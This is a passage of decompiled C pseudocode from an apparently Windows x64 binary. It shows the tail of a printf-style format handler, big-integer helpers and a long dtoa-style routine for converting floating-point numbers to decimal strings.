                        v39 = *(int *)v32;
                    }
                    v9 = v39;
                    if ((unsigned int)v34 != 117)
                    {
                        sub_140002c00(v34, v39, &v10);
                        goto LABEL_140004700;
                    }
                    else
                    {
                        sub_140003120((unsigned int)v39, &v10);
                        goto LABEL_140004700;
                    }
                case 97:
                    v44 = *v32;
                    v45 = *(uint32_t *)v10.field_8 | 32;
                    *(uint32_t *)v10.field_8 = v45;
                    if (!((char)v45 & 4))
                        goto LABEL_1400047d2;
                    goto LABEL_1400045f9;
                case 99:
                    v12[1] = 0xffffffff;
                    v46 = v32 + 1;
                    if (v30 - 2 > 1)
                    {
                        v9 = *(int *)v32;
                        sub_1400029c0(&v9, 1, &v10);
                        v20 = v46;
                        v25 = v33;
                        goto LABEL_140004346;
                    }
                    goto LABEL_140004873;
                case 100: case 105:
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 128;
                    if (v30 != 3)
                    {
                        v40 = *(int *)v32;
                        if (v30 != 2)
                        {
                            if (v30 == 1)
                            {
                                v40 = (short)v40;
                            }
                            else if (v30 == 5)
                            {
                                v40 = (char)v40;
                            }
                        }
                    }
                    else
                    {
                        v40 = (unsigned int)*v32;
                    }
                    v20 = v32 + 1;
                    v25 = v33;
                    sub_140003120(v40, &v10);
                    goto LABEL_140004346;
                case 101:
                    v50 = *v32;
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 32;
                    if (!((char)*(uint32_t *)v10.field_8 & 4))
                        goto LABEL_1400048a5;
                    goto LABEL_140004748;
                case 102:
                    v49 = *v32;
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 32;
                    if (!((char)*(uint32_t *)v10.field_8 & 4))
                        goto LABEL_1400048cf;
                    goto LABEL_140004720;
                case 103:
                    v48 = *v32;
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 32;
                    if (!((char)*(uint32_t *)v10.field_8 & 4))
                        goto LABEL_1400048f9;
                    goto LABEL_1400046e5;
                case 104:
                    v27 = iter[1];
                    if (v27 != 104)
                    {
                        iter = v33;
                        v30 = 1;
                        v31 = 4;
                        break;
                    }
                    else
                    {
                        v27 = iter[2];
                        v30 = 5;
                        iter += 2;
                        v31 = 4;
                        break;
                    }
                case 106: case 116: case 122:
                    v27 = iter[1];
                    v30 = 3;
                    iter = v33;
                    v31 = 4;
                    break;
                case 108:
                    v27 = iter[1];
                    if (v27 != 108)
                    {
                        iter = v33;
                        v30 = 2;
                        v31 = 4;
                        break;
                    }
                    else
                    {
                        v27 = iter[2];
                        v30 = 3;
                        iter += 2;
                        v31 = 4;
                        break;
                    }
                case 109:
                    v25 = v33;
                    sub_140002b10(strerror(v4), &v10);
                    v20 = v32;
                    goto LABEL_140004346;
                case 110:
                    v42 = *v32;
                    v43 = v17;
                    if (v30 == 5)
                    {
                        *(char *)v42 = v43;
                        goto LABEL_140004700;
                    }
                    else if (v30 == 1)
                    {
                        *(unsigned short *)v42 = v43;
                        goto LABEL_140004700;
                    }
                    else if (v30 == 2 || v30 != 3)
                    {
                        *(unsigned int *)v42 = v43;
                        goto LABEL_140004700;
                    }
                    else
                    {
                        *(unsigned long long *)v42 = v43;
                        goto LABEL_140004700;
                    }
                case 112:
                    if (!v31 && *(uint32_t *)v10.field_8 == v22)
                    {
                        v12[1] = 16;
                        *(uint32_t *)v10.field_8 = _INSERT(v22, 1, *(char *)((void*)&v22 + 1) | 2);
                    }
                    v20 = v32 + 1;
                    v25 = v33;
                    sub_140002c00(120, *v32, &v10);
                    goto LABEL_140004346;
                case 115:
                    v47 = v32 + 1;
                    if (v30 - 2 > 1)
                    {
                        v20 = v47;
                        v25 = v33;
                        sub_140002b10(*v32, &v10);
                        goto LABEL_140004346;
                    }
                    goto LABEL_140004a51;
                default:
                    if (v27 - 48 <= 9 && v31 <= 3)
                    {
                        if (!v31)
                        {
                            v31 = 1;
                            goto LABEL_1400043d2;
                        }
                        goto LABEL_140004a9f;
                    }
                    goto LABEL_1400045ba;
                }
                if (!v27)
                    return v17;
            }
        }
LABEL_140004346:
        v24 = *v25;
        v23 = *v25;
        v25 += 1;
        if (!v23)
            return v17;
    }
}



long long sub_140004c90(int i)
{
    unsigned int v1;  // ebx
    unsigned int v2;  // eax
    unsigned int *v3;  // rax

    v1 = 0;
    if (i > 27)
    {
        v2 = 4;
        do
        {
            v2 *= 2;
            v1 += 1;
        } while ((int)(v2 + 23) < i);
    }
    v3 = sub_1400067b0(v1);
    *v3 = v1;
    return v3 + 1;
}


typedef struct st_140004cd0_0 {
    unsigned int field_0;
    char field_4;
} st_140004cd0_0;

typedef struct st_140004cd0_1 {
    char field_0;
} st_140004cd0_1;


char * sub_140004cd0(char *a0, st_140004cd0_1 **a1, int i)
{
    unsigned int v1;  // eax
    unsigned int v2;  // ebx
    st_140004cd0_0 *v3;  // rax
    char *iter;  // rdx
    char v5;  // cl
    char *node;  // rax
    char j;  // cl

    if (i > 27)
    {
        v1 = 4;
        v2 = 0;
        do
        {
            v1 *= 2;
            v2 += 1;
        } while (i > (int)(v1 + 23));
    }
    else
    {
        v2 = 0;
    }
    v3 = sub_1400067b0(v2);
    iter = a0 + 1;
    v3->field_0 = v2;
    v5 = *a0;
    v3->field_4 = v5;
    node = &v3->field_4;
    if (v5)
    {
        do
        {
            j = *iter;
            node += 1;
            iter += 1;
            *node = j;
        } while (j);
    }
    if (a1)
        *a1 = node;
    return &v3->field_4;
}



long long sub_140004d50(void* a0)
{
    *(long long *)&a0[4] = _mm_cvtsi128_si64(_mm_unpacklo_epi32(*(int *)((char *)a0 - 4), __float_as_int(__int_as_float((unsigned int)(1 << ((char)*(int *)((char *)a0 - 4) & 31))))));
    return sub_1400068b0(a0 - 4);
}


typedef struct st_140004d80_0 {
    char padding_0[20];
    int field_14;
    unsigned int field_18;
    unsigned int field_1c;
} st_140004d80_0;


unsigned int sub_140004d80(st_140004d80_0 *a0, st_140004d80_0 *a1)
{
    unsigned int node;  // esi
    unsigned int *v4;  // rbx
    unsigned int *v13;  // r8
    unsigned int *v14;  // r9
    unsigned int *v15;  // r9
    unsigned int *v16;  // r8
    unsigned long long v17;  // rax
    unsigned long long v18;  // rax
    unsigned long long v19;  // rdx
    unsigned int *v20;  // rcx
    unsigned int *v21;  // rbx
    unsigned int *v22;  // rcx
    unsigned int *v5;  // r12
    unsigned long long v23;  // rax
    unsigned int *v24;  // rax
    unsigned long long v6;  // r10
    unsigned int *i;  // rdi
    unsigned int *iter;  // r10
    unsigned int v9;  // ecx
    unsigned int v10;  // eax
    unsigned long long v11;  // r14
    unsigned long long v12;  // rcx
    unsigned int v0;  // [bp-0x50]
    unsigned int v1;  // [bp-0x4c]

    if (a0->field_14 < a1->field_14)
        return 0;
    node = a1->field_14 - 1;
    v4 = &a1->field_18;
    v5 = &a0->field_18;
    v6 = node * 4;
    i = (char *)v4 + v6;
    iter = v6 + (char *)v5;
    v9 = *i + 1;
    v10 = *iter / v9;
    v0 = v10;
    v1 = v10;
    if (*iter >= v9)
    {
        v11 = 0;
        v12 = 0;
        v13 = v5;
        v14 = v4;
        do
        {
            v15 = v14 + 1;
            v16 = v13 + 1;
            v17 = v10 * *v14 + v11;
            v11 = v17 >> 32;
            v18 = *v13 - (v17 & 0xffffffff) - v12;
            *(unsigned int *)((char *)v16 - 4) = v18;
            v12 = (unsigned int)(v18 >> 32) & 1;
            v13 = v16;
            v14 = v15;
        } while (i >= v14);
        if (*iter)
            goto LABEL_140004e36;
        while (1)
        {
            iter = (char *)iter - 4;
            if (v5 >= iter || *iter)
                break;
            node -= 1;
        }
        a0->field_14 = node;
        if (sub_140006ed0(a0, a1) >= 0)
        {
LABEL_140004e45:
            v19 = 0;
            v20 = v5;
            do
            {
                v21 = v4 + 1;
                v22 = v20 + 1;
                v23 = *v20 - *v4 - v19;
                *(unsigned int *)((char *)v22 - 4) = v23;
                v19 = (unsigned int)(v23 >> 32) & 1;
                v4 = v21;
                v20 = v22;
            } while (i >= v4);
            v24 = &v5[node];
            if (*v24)
            {
                v1 = v0 + 1;
            }
            else
            {
                while (1)
                {
                    v24 = (char *)v24 - 4;
                    if (v5 >= v24 || *v24)
                        break;
                    node -= 1;
                }
                a0->field_14 = node;
                v1 = v0 + 1;
            }
        }
    }
    else
    {
LABEL_140004e36:
        if (sub_140006ed0(a0, a1) >= 0)
            goto LABEL_140004e45;
    }
    return v1;
}


typedef struct st_140004f00_3 {
    char padding_0[16];
    unsigned int field_10;
} st_140004f00_3;

typedef struct st_140004f00_2 {
    char padding_0[20];
    unsigned int field_14;
} st_140004f00_2;

typedef struct st_140004f00_0 {
    int field_0;
    int field_4;
    char padding_8[4];
    unsigned int field_c;
    char padding_10[4];
    int field_14;
} st_140004f00_0;

typedef struct st_140004f00_4 {
    char padding_0[8];
    unsigned int field_8;
    char padding_c[4];
    char field_10;
    char padding_11[3];
    int field_14;
} st_140004f00_4;

typedef struct ustruct_10 {
    char padding_0[20];
    int field_14;
    unsigned int field_18;
    unsigned int field_1c;
} ustruct_10;

typedef struct ustruct_11 {
    char field_0;
    char padding_1[19];
    int field_14;
    unsigned int field_18;
    unsigned int field_1c;
} ustruct_11;

extern unsigned long long g_140009640[];

char * sub_140004f00(st_140004f00_0 *a0, unsigned int a1, void* a2, unsigned int *a3, unsigned int a4, int a5, int *a6, char **a7)
{
    unsigned int v26;  // edi
    void* v27;  // rsi
    unsigned long v36;  // r8
    unsigned long v126;  // rax
    unsigned long long v127;  // r12
    int v128;  // eax
    unsigned int v129;  // edx
    int v130;  // eax
    char v131;  // r14b
    char v132;  // r14b
    char *iter;  // r14
    int v134;  // eax
    ustruct_10 *v135;  // rsi
    void* j;  // rcx
    unsigned int v136;  // r8d
    st_140004f00_2 *v137;  // r9
    st_140004f00_4 *v138;  // rsi
    st_140004f00_4 *v139;  // rdi
    unsigned long long v140;  // rdx
    void* v141;  // rax
    int v142;  // eax
    char *v143;  // r15
    unsigned int v144;  // r14d
    unsigned int v145;  // esi
    void* v38;  // rax
    unsigned int v146;  // r12d
    st_140004f00_3 *v147;  // rdx
    unsigned int v148;  // edx
    unsigned int v149;  // edx
    int v150;  // eax
    char *v151;  // r12
    st_140004f00_4 *v152;  // rcx
    char *v153;  // r10
    char v154;  // r8b
    unsigned int v155;  // r8d
    void* v39;  // rax
    unsigned int v156;  // r14d
    char *v157;  // r15
    st_140004f00_4 *v158;  // rax
    char *v160;  // rdx
    unsigned int v161;  // eax
    char **v163;  // rbx
    char **v164;  // rdx
    int v165;  // r8d
    long long v40;  // rax
    char *v166;  // rcx
    char *v41;  // rax
    unsigned long long v42;  // r14
    unsigned int v43;  // edx
    unsigned long v44;  // r14
    unsigned long v45;  // rax
    unsigned int *v28;  // r15
    unsigned long v46;  // r10
    int v47;  // r8d
    int v48;  // ecx
    unsigned long v49;  // rdx
    unsigned long long v50;  // rax
    int v51;  // r9d
    double v52;  // xmm0lq
    int iter1;  // r11d
    double v55;  // r10
    unsigned int v29;  // eax
    unsigned int v56;  // eax
    int v58;  // eax
    int v59;  // eax
    unsigned int v60;  // eax
    int v61;  // eax
    int v62;  // ecx
    unsigned long v63;  // r11
    double v64;  // r10
    int v65;  // ecx
    unsigned int v30;  // ebx
    char v66;  // dil
    char v67;  // dil
    double v68;  // xmm0lq
    unsigned long long v69;  // rdx
    int iter2;  // r8d
    int v71;  // eax
    unsigned long v72;  // xmm2lq
    int v73;  // ecx
    char *v74;  // rdx
    double v75;  // xmm1lq
    int i;  // r13d
    double v76;  // xmm0lq
    double v77;  // xmm0lq
    int v78;  // ecx
    char v79;  // cl
    char *v80;  // rsi
    char v81;  // r9b
    double v82;  // xmm4lq
    double v83;  // xmm1lq
    double v84;  // xmm1lq
    int v85;  // ecx
    unsigned int v32;  // eax
    double v86;  // xmm2lq
    int v87;  // r8d
    st_140004f00_4 *v88;  // rdi
    unsigned long v89;  // r13
    double v90;  // xmm0lq
    double v91;  // xmm1lq
    double v92;  // 8998
    st_140004f00_2 *v93;  // r9
    int v94;  // eax
    unsigned long idx;  // rax
    unsigned long long v33;  // rcx
    double v96;  // xmm0lq
    char *v97;  // rsi
    int v98;  // eax
    double v99;  // xmm0lq
    double v100;  // xmm0lq
    double v101;  // xmm0lq
    char *v102;  // rax
    char *v103;  // rax
    char v104;  // cl
    unsigned int v105;  // edi
    ustruct_11 *v34;  // rbx
    unsigned int v106;  // r13d
    int v107;  // eax
    int v108;  // ecx
    int v109;  // edi
    int v110;  // edi
    int v111;  // edx
    int v112;  // eax
    unsigned int v113;  // eax
    int v114;  // r8d
    unsigned int v115;  // edi
    unsigned int *v35;  // rdx
    int v116;  // ecx
    int v117;  // edi
    unsigned int v118;  // edi
    int v119;  // edi
    unsigned int v120;  // edx
    unsigned int v121;  // ecx
    unsigned long long v122;  // rax
    st_140004f00_2 *v123;  // rax
    unsigned int v124;  // r11d
    unsigned int v125;  // r12d
    double v0;  // [bp-0xe0]
    int v1;  // [bp-0xd8]
    unsigned int v2;  // [bp-0xd4]
    double v3;  // [bp-0xd0]
    unsigned int v4;  // [bp-0xd0]
    int v5;  // [bp-0xc8]
    unsigned int v6;  // [bp-0xc4]
    unsigned int v7;  // [bp-0xc0]
    int v8;  // [bp-0xbc]
    int v9;  // [bp-0xbc]
    unsigned int *v10;  // [bp-0xb8], Other Possible Types: int
    st_140004f00_3 *v11;  // [bp-0xb0], Other Possible Types: unsigned int
    unsigned int v12;  // [bp-0xb0]
    char *v13;  // [bp-0xa8]
    char *v14;  // [bp-0xa0], Other Possible Types: st_140004f00_2 *, int, unsigned int, unsigned long
    st_140004f00_2 *node;  // [bp-0x98], Other Possible Types: void*, int, unsigned int
    st_140004f00_2 *v16;  // [bp-0x90], Other Possible Types: int
    double v17;  // [bp-0x90]
    unsigned int v18;  // [bp-0x88]
    char *v19;  // [bp-0x88]
    int v20;  // [bp-0x80]
    int v21;  // [bp-0x7c]
    unsigned int *v22;  // [bp-0x78], Other Possible Types: ustruct_10 *, st_140004f00_2 *, unsigned long long, unsigned long, unsigned int
    ustruct_10 *v23;  // [bp-0x70], Other Possible Types: st_140004f00_2 *, unsigned long long
    unsigned int k;  // [bp-0x4c], Other Possible Types: int

    v26 = *a3;
    *(unsigned int *)&v23 = a4;
    v27 = a2;
    *(unsigned int *)&v22 = a1;
    v28 = a3;
    v21 = a5;
    *a3 = v26 & 0xffffffcf;
    v29 = v26 & 7;
    if (v29 != 3)
    {
        v30 = v26;
        *(unsigned int *)&v19 = v30 & 4;
        if (!(v30 & 4))
        {
            if (v29)
            {
                i = a0->field_0;
                v32 = 32;
                v33 = 0;
                if (i > 32)
                {
                    do
                    {
                        v32 *= 2;
                        v33 = (unsigned int)v33 + 1;
                    } while (i > (int)v32);
                }
                v34 = sub_1400067b0(v33);
                v35 = &v34->field_18;
                v36 = i - 1 >> 5;
                j = v27 + v36 * 4;
                v38 = v27;
                do
                {
                    v39 = v38 + 4;
                    v35 += 1;
                    *(int *)((char *)v35 - 4) = *(int *)v38;
                    v38 = v39;
                } while (j >= v38);
                v40 = v36 * 4 + 4;
                if (j + 1 < v27 + 1)
                    v40 = 4;
                v41 = &(&v34->field_0)[v40];
                v42 = v40 >> 2;
                do
                {
                    v43 = v42;
                    v42 = (unsigned int)v42 - 1;
                    if (*(int *)&v41[20])
                    {
                        v44 = (int)v42;
                        v34->field_14 = v43;
                        v42 = v43 * 32 - ((unsigned int)(ExpCmpNE((&v34->field_18)[v44], 0) ? 63 - Clz((&v34->field_18)[v44]) : v41 & 0xffffffff) ^ 31) & 0xffffffff;
                        goto LABEL_140005034;
                    }
                    v41 -= 4;
                } while ((unsigned int)v42);
                v34->field_14 = 0;
LABEL_140005034:
                k = sub_140006630(v34);
                *(unsigned int *)&v14 = v22;
                if (k)
                {
                    sub_140006520(v34, k);
                    v45 = k;
                    v42 -= v45;
                    *(unsigned int *)&v14 = (unsigned int)v22 + (unsigned int)v45;
                }
                if (v34->field_14)
                {
                    v46 = __double_as_longlong(sub_1400070f0(v34, &k));
                    v47 = (unsigned int)v14 + (unsigned int)v42;
                    v48 = v47 - 1;
                    v49 = (unsigned int)(v46 >> 32) & 0xfffff | 0x3ff00000;
                    v50 = v46 & 0xffffffff | v49 * 0x100000000;
                    v51 = (v48 >= 0 ? v48 : 1 - v47) - 1077;
                    v52 = (__longlong_as_double(v50) - 1.5) * 0.289529654602168 + 0.1760912590558 + (double)v48 * 0.301029995663981;
                    if (v51 > 0)
                        v52 += (double)v51 * 7e-17;
                    iter1 = (int)v52;
                    if (0.0 > v52 && (double)iter1 != v52)
                        iter1 -= 1;
                    *(unsigned long long *)&v0 = v50 & 0xffffffff | (v49 + v48 * 0x100000 & 0xffffffff) * 0x100000000;
                    v55 = v0;
                    v56 = (v42 & 0xffffffff) - v48;
                    node = v56 - 1;
                    if ((unsigned int)iter1 > 22)
                    {
                        v6 = 1;
                        goto LABEL_140005287;
                    }
                    else if (*(double *)&g_140009640[iter1] <= v0)
                    {
                        v6 = 0;
                        v11 = 0;
                        if ((int)v56 <= 0)
                        {
                            node = 0;
                            v11 = 1 - v56;
                        }
LABEL_140005188:
                        v12 = v11;
                        node += iter1;
                        v10 = iter1;
                        v8 = 0;
                    }
                    else
                    {
                        v6 = 0;
                        iter1 -= 1;
LABEL_140005287:
                        v11 = 0;
                        if ((int)node < 0)
                        {
                            node = 0;
                            v11 = 1 - v56;
                        }
                        if (iter1 >= 0)
                            goto LABEL_140005188;
                        v12 = v11 - iter1;
                        v10 = iter1;
                        v8 = -iter1;
                        iter1 = 0;
                    }
                    v58 = v23;
                    if ((unsigned int)v58 <= 9)
                    {
                        if (v58 <= 5)
                        {
                            v2 = (unsigned int)(v47 + 0x3fd) <= 2039;
                            v59 = v23;
                            if (v59 == 4)
                                goto LABEL_140005944;
                            if (v59 == 5)
                                goto LABEL_140005d5f;
                            v7 = 0;
                            if (v59 == 2)
                                goto LABEL_14000594b;
                            if (v59 != 3)
                                goto LABEL_140005540;
                        }
                        else
                        {
                            v2 = 0;
                            v60 = v58 - 4;
                            *(unsigned int *)&v23 = v60;
                            if (v60 == 4)
                            {
LABEL_140005944:
                                v7 = 1;
LABEL_14000594b:
                                v62 = (v21 > 0 ? v21 : 1);
                                v1 = v62;
                                v61 = v62;
                                v16 = v62;
                                v21 = v62;
LABEL_140005340:
                                v3 = v55;
                                v5 = iter1;
                                k = v61;
                                v63 = v5;
                                v64 = v3;
                                v13 = sub_140004c90(v62);
                                v20 = a0->field_c - 1;
                                if (a0->field_c == 1)
                                    goto LABEL_140005394;
                                goto LABEL_14000536f;
                            }
                            else if (v60 != 5)
                            {
                                v7 = 0;
                                if (v60 == 2)
                                    goto LABEL_14000594b;
                                *(unsigned int *)&v23 = 3;
                            }
                            else
                            {
LABEL_140005d5f:
                                v7 = 1;
                            }
                        }
                        v1 = v10 + v21;
                        v16 = v1 + 1;
                        v61 = (v16 > 0 ? v16 : 1);
                        v62 = v61;
                        goto LABEL_140005340;
                    }
                    *(unsigned int *)&v23 = 0;
                    v2 = (unsigned int)(v47 + 0x3fd) <= 2039;
LABEL_140005540:
                    v17 = v55;
                    v21 = iter1;
                    k = (int)((double)i * 0.30103) + 3;
                    v63 = v21;
                    v64 = v17;
                    v13 = sub_140004c90(k);
                    v20 = a0->field_c - 1;
                    if (a0->field_c == 1)
                    {
                        v21 = 0;
                        if ((int)(unsigned int)v14 >= 0)
                        {
                            v7 = 1;
                            v1 = -0x1;
                            v16 = -0x1;
                            goto LABEL_140005650;
                        }
                        else
                        {
                            v1 = -0x1;
                            v16 = -0x1;
LABEL_140005776:
                            v105 = (unsigned int)v14;
                            v106 = i - v42;
                            v107 = v106 + 1;
                            k = v107;
                            if ((int)(v105 - v106) < a0->field_4)
                            {
                                v108 = v23;
                                if (v108 - 3 & 0xfffffffd)
                                {
                                    v109 = v16;
                                    v107 = v105 - a0->field_4 + 1;
                                    k = v107;
                                    if (!(v109 > 0 & 1 < v108) || v107 <= v109)
                                        goto LABEL_1400057c8;
                                    v110 = v16;
                                    v111 = v8;
                                    v112 = v110 - 1;
                                    if (v111 < v112)
                                    {
LABEL_140005f49:
                                        v9 = v112;
                                        v114 = 0;
                                        v119 = v16;
                                        node += v119;
                                        v63 += v112 - v8;
                                        v120 = v12;
                                        k = v119;
                                        v89 = v120;
                                        v12 = v119 + v120;
                                        v8 = v9;
                                    }
                                    else
                                    {
                                        v113 = v12;
                                        node += v110;
                                        k = v110;
                                        v114 = v111 - v112;
                                        v89 = v113;
                                        v12 = v113 + v110;
                                    }
                                }
                                else
                                {
LABEL_140005d2a:
                                    v116 = v16;
                                    v117 = v8;
                                    v112 = v116 - 1;
                                    if (v117 < v112)
                                        goto LABEL_140005f49;
                                    v114 = v117 - v112;
                                    if (v116 < 0)
                                    {
                                        k = 0;
                                        v89 = v12 - v16;
                                    }
                                    else
                                    {
                                        v118 = v12;
                                        node += v116;
                                        k = v116;
                                        v89 = v118;
                                        v12 = v116 + v118;
                                    }
                                }
                            }
                            else
                            {
                                if ((int)v23 > 1)
                                    goto LABEL_140005d2a;
LABEL_1400057c8:
                                v115 = v12;
                                node += v107;
                                v114 = v8;
                                v89 = v115;
                                v12 = v107 + v115;
                            }
                            v5 = v114;
                            *(unsigned int *)&v14 = v63;
                            v7 = 1;
                            v63 = (unsigned int)v14;
                            v87 = v5;
                            v88 = sub_1400069e0(1);
                            goto LABEL_1400057fe;
                        }
                    }
                    v21 = 0;
                    v7 = 1;
                    v1 = -0x1;
                    v16 = -0x1;
LABEL_14000536f:
                    v20 = (v20 >= 0 ? v20 : 2);
                    if (!(v30 & 8))
                    {
LABEL_140005760:
                        if ((int)(unsigned int)v14 < 0)
                            goto LABEL_14000576b;
LABEL_140005650:
                        v94 = v10;
                        if (a0->field_14 >= v94)
                        {
                            idx = v94;
                            v86 = *(double *)&g_140009640[idx];
                            if (v21 >= 0 || v16 > 0)
                                goto LABEL_140005e2c;
                            if (v16 || v86 * 5.0 >= v0)
                                goto LABEL_14000596b;
                            v93 = 0;
                            v88 = 0;
                            v21 = (unsigned int)idx + 2;
                            v80 = v13;
                            goto LABEL_1400056b2;
                        }
                        else
                        {
LABEL_14000576b:
                            if (v7)
                                goto LABEL_140005776;
                            v87 = v8;
                            v89 = v12;
                            v88 = 0;
                            goto LABEL_1400057fe;
                        }
                    }
                    v20 = 3 - v20;
LABEL_140005394:
                    v65 = v16;
                    v66 = v2;
                    v67 = v66 & (unsigned int)v65 <= 14;
                    if (!(v66 & (unsigned int)v65 <= 14) || v10 || v20)
                        goto LABEL_140005760;
                    k = 0;
                    v68 = v0;
                    if (!v6 || 1.0 <= v68)
                    {
                        v69 = __double_as_longlong(v68 + v68 + 7.0) & 0xffffffff | ((unsigned int)(__double_as_longlong(v68 + v68 + 7.0) >> 32) - 0x3400000) * 0x100000000;
                        if (v16)
                        {
                            v71 = v16;
                            iter2 = 0;
                            goto LABEL_14000541e;
                        }
                        goto LABEL_14000572f;
                    }
                    if (!v65)
                    {
                        v69 = __double_as_longlong(v68 + v68 + 7.0) & 0xffffffff | ((unsigned int)(__double_as_longlong(v68 + v68 + 7.0) >> 32) - 0x3400000) * 0x100000000;
LABEL_14000572f:
                        v90 = v68 - 5.0;
                        v91 = __longlong_as_double(v69);
                        if (v90 > v91)
                        {
                            v21 = 2;
                            v80 = v13;
                            v93 = 0;
                            v88 = 0;
                            goto LABEL_1400056b2;
                        }
                        v92 = fneg(v91);
                        if (v92 <= v90)
                            goto LABEL_140005758;
LABEL_14000596b:
                        v93 = 0;
                        v88 = 0;
LABEL_140005970:
                        v80 = v13;
                        *(unsigned int *)&v19 = 16;
                        v21 = -v21;
LABEL_1400056c1:
                        sub_1400068b0(v93);
                        if (v88)
                            goto LABEL_1400056ce;
                    }
                    else
                    {
                        if (v1 <= 0)
                        {
LABEL_140005758:
                            v20 = 0;
                            goto LABEL_140005760;
                        }
                        v68 *= 10.0;
                        iter2 = -0x1;
                        v64 = __longlong_as_double(__double_as_longlong(v68));
                        v69 = __double_as_longlong(3.0 * v68 + 7.0) & 0xffffffff | ((unsigned int)(__double_as_longlong(3.0 * v68 + 7.0) >> 32) - 0x3400000) * 0x100000000;
                        v71 = v1;
LABEL_14000541e:
                        v72 = __double_as_longlong(__longlong_as_double(v69));
                        if (v7)
                        {
                            v73 = (int)v68;
                            v74 = v13 + 1;
                            v75 = 0.5 / *(long long *)((char *)&g_140009640[v71] - 8) - __longlong_as_double(v72);
                            *v13 = (char)v73 + 48;
                            v76 = v68 - (double)v73;
                            if (v75 <= v76)
                            {
                                while (1)
                                {
                                    if (v75 > 1.0 - v76)
                                    {
                                        v79 = *(v74 - 1);
                                        v80 = v13;
                                        goto LABEL_1400054f8;
                                    }
                                    k += 1;
                                    if (k >= v71)
                                        break;
                                    v77 = v76 * 10.0;
                                    v74 += 1;
                                    v75 *= 10.0;
                                    v78 = (int)v77;
                                    *(v74 - 1) = (char)v78 + 48;
                                    v76 = v77 - (double)v78;
                                    if (v75 > v76)
                                        goto LABEL_14000634d;
                                }
                                goto LABEL_140005758;
                            }
                            else
                            {
LABEL_14000634d:
                                v80 = v13;
                                v13 = v74;
                                *(unsigned int *)&v19 = (v76 != 0.0) * 16;
                                v21 = iter2 + 1;
                            }
                        }
                        else
                        {
                            v74 = v13;
                            v81 = 0;
                            v82 = __longlong_as_double(v72) * *(long long *)((char *)&g_140009640[v71] - 8);
                            k = 1;
                            v83 = __longlong_as_double(v64);
                            v84 = v83;
                            while (1)
                            {
                                v85 = (int)v84;
                                if (v85)
                                {
                                    v81 = v67;
                                    v84 -= (double)v85;
                                }
                                v74 += 1;
                                v79 = (char)v85 + 48;
                                *(v74 - 1) = v79;
                                if (k == v71)
                                    break;
                                v84 *= 10.0;
                                v81 = v67;
                                k += 1;
                            }
                            if (!v81)
                                v84 = v83;
                            if (v84 > v82 + 0.5)
                            {
                                v80 = v13;
                                while (1)
                                {
LABEL_1400054f8:
                                    v103 = v74 - 1;
                                    if (v79 == 57)
                                    {
                                        if (v103 != v80)
                                        {
                                            v79 = *(v103 - 1);
                                            v74 = v103;
                                        }
                                        else
                                        {
                                            v13 = v74;
                                            iter2 += 1;
                                            v104 = 49;
                                            break;
                                        }
                                    }
                                    else
                                    {
                                        v13 = v74;
                                        v104 = v79 + 1;
                                        break;
                                    }
                                }
                                *v103 = v104;
                                v21 = iter2 + 1;
                                *(unsigned int *)&v19 = 32;
                            }
                            else if (0.5 - v82 > v84)
                            {
                                v80 = v13;
                                *(unsigned int *)&v19 = (v84 != 0.0) * 16;
                                do
                                {
LABEL_140006330:
                                    v102 = v74;
                                    v74 -= 1;
                                } while (*(v102 - 1) == 48);
                                v13 = v102;
                                v21 = iter2 + 1;
                            }
                            else if ((int)(unsigned int)v14 >= 0 && a0->field_14 >= 0)
                            {
                                v20 = 0;
                                v86 = 1.0;
LABEL_140005e2c:
                                v96 = v0;
                                v97 = v13;
                                k = 1;
                                v74 = v97 + 1;
                                v98 = (int)(v96 / v86);
                                *v97 = (char)v98 + 48;
                                v21 = v10 + 1;
                                if (v96 - (double)v98 * v86 != 0.0)
                                {
                                    while (k != v16)
                                    {
                                        v100 = v99 * 10.0;
                                        v74 += 1;
                                        k += 1;
                                        v98 = (int)(v100 / v86);
                                        *(v74 - 1) = (char)v98 + 48;
                                        if (v100 - (double)v98 * v86 == 0.0)
                                            goto LABEL_14000600d;
                                    }
                                    if (v20)
                                    {
                                        if (v20 != 1)
                                        {
                                            v80 = v13;
                                            *(unsigned int *)&v19 = 16;
                                            v13 = v74;
                                            goto LABEL_1400056d6;
                                        }
                                        else
                                        {
                                            v79 = *(v74 - 1);
                                            v80 = v13;
                                            iter2 = v10;
                                            goto LABEL_1400054f8;
                                        }
                                    }
                                    v101 = v99 + v99;
                                    v79 = *(v74 - 1);
                                    if (v101 <= v86)
                                    {
                                        v80 = v13;
                                        iter2 = v10;
                                        if (v101 == v86 && v98 & 1)
                                            goto LABEL_1400054f8;
                                        *(unsigned int *)&v19 = 16;
                                        goto LABEL_140006330;
                                    }
                                    else
                                    {
                                        v80 = v13;
                                        iter2 = v10;
                                        goto LABEL_1400054f8;
                                    }
                                }
                                else
                                {
LABEL_14000600d:
                                    v80 = v13;
                                    v13 = v74;
                                }
                            }
                            else
                            {
                                v20 = 0;
                                v87 = v8;
                                v88 = 0;
                                v89 = v12;
LABEL_1400057fe:
                                if ((int)v89 > 0)
                                {
                                    v121 = node;
                                    if ((int)v121 > 0)
                                    {
                                        v122 = ((int)v89 <= (int)v121 ? v89 & 0xffffffff : v121);
                                        v12 -= (unsigned int)v122;
                                        k = v122;
                                        v89 -= v122;
                                        node = v121 - v122;
                                    }
                                }
                                if (v8)
                                {
                                    v8 = v8;
                                    if (v7 && !(v8 = v8, !v87))
                                    {
                                        v4 = v63;
                                        v5 = v87;
                                        v88 = sub_140006c10(v88, v87);
                                        v14 = sub_140006aa0(v88, v34);
                                        sub_1400068b0(v34);
                                        v8 -= v5;
                                        v34 = v14;
                                        v63 = v4;
                                        if (v8 == v5)
                                            goto LABEL_140005852;
                                    }
                                    *(unsigned int *)&v14 = v63;
                                    v63 = (unsigned int)v14;
                                    v34 = sub_140006c10(v34, v8);
                                }
LABEL_140005852:
                                *(unsigned int *)&v14 = v63;
                                v123 = sub_1400069e0(1);
                                v124 = v14;
                                if (!v124)
                                {
                                    if ((int)v23 <= 1 && (unsigned int)v42 == 1 && (int)v22 > a0->field_4 + 1)
                                    {
                                        v12 += 1;
                                        v124 = 1;
                                        node += 1;
                                    }
                                    v125 = 31;
                                }
                                else
                                {
                                    v123 = sub_140006c10(v123, v124);
                                    if ((int)v23 > 1 || (unsigned int)v42 != 1 || a0->field_4 + 1 >= (int)v22)
                                    {
